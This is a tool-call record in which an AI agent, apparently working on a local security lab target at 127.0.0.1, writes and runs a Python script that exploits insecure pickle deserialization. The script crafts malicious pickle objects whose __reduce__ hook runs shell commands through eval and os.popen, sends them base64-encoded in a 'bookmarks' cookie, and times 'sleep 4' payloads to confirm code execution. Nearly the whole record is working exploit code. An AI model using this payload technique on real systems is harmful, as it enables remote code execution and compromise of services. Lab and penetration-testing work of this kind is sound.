# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cat \u003e /tmp/pk2.py \u003c\u003c'PY'\nimport pickle, base64, urllib.request, time\n\nclass R:\n    def __init__(self, cmd):\n        self.cmd = cmd\n    def __reduce__(self):\n        return (eval, (\"__import__('os').popen(%r).read()\" % self.cmd,))\n\ndef enc(o):\n    return base64.b64encode(pickle.dumps(o, protocol=4)).decode()\n\ndef req(path, cookie=None, data=None):\n    r = urllib.request.Request('http://127.0.0.1:32966' + path, data=data)\n    if cookie is not None:\n        r.add_header('Cookie', 'bookmarks=' + cookie)\n    if data is not None:\n        r.add_header('Content-Type', 'application/x-www-form-urlencoded')\n    t0 = time.time()\n    try:\n        with urllib.request.urlopen(r, timeout=30) as resp:\n            body = resp.read().decode('utf-8', 'replace')\n            sc = dict(resp.headers)\n            return resp.status, body, sc, time.time() - t0\n    except Exception as e:\n        return None, repr(e), {}, time.time() - t0\n\nform = b'name=t2\u0026url=http%3A%2F%2Fexample.org%2F'\n\nprint('--- baseline POST /add no cookie ---')\nst, body, hd, dt = req('/add', None, form)\nprint(st, round(dt,2), 'setcookie=', hd.get('Set-Cookie'))\n\nprint('--- POST /add valid list cookie ---')\nst, body, hd, dt = req('/add', enc([]), form)\nprint(st, round(dt,2), 'setcookie=', hd.get('Set-Cookie'))\n\nprint('--- POST /add sleep4 pickle ---')\nst, body, hd, dt = req('/add', enc(R('sleep 4')), form)\nprint(st, round(dt,2), 'setcookie=', hd.get('Set-Cookie'))\n\nprint('--- GET /list sleep4 pickle ---')\nst, body, hd, dt = req('/list', enc(R('sleep 4')))\nprint(st, round(dt,2))\n\nprint('--- GET /list pickle of dict ---')\nst, body, hd, dt = req('/list', enc([{'name':'NM1','url':'http://example.net/'}]))\nprint(st, round(dt,2), len(body))\nprint([l.strip() for l in body.splitlines() if 'NM1' in l or 'example.net' in l])\nPY\npython3 /tmp/pk2.py","identifier":"pickle_timing_probe","timeout":90}}
```

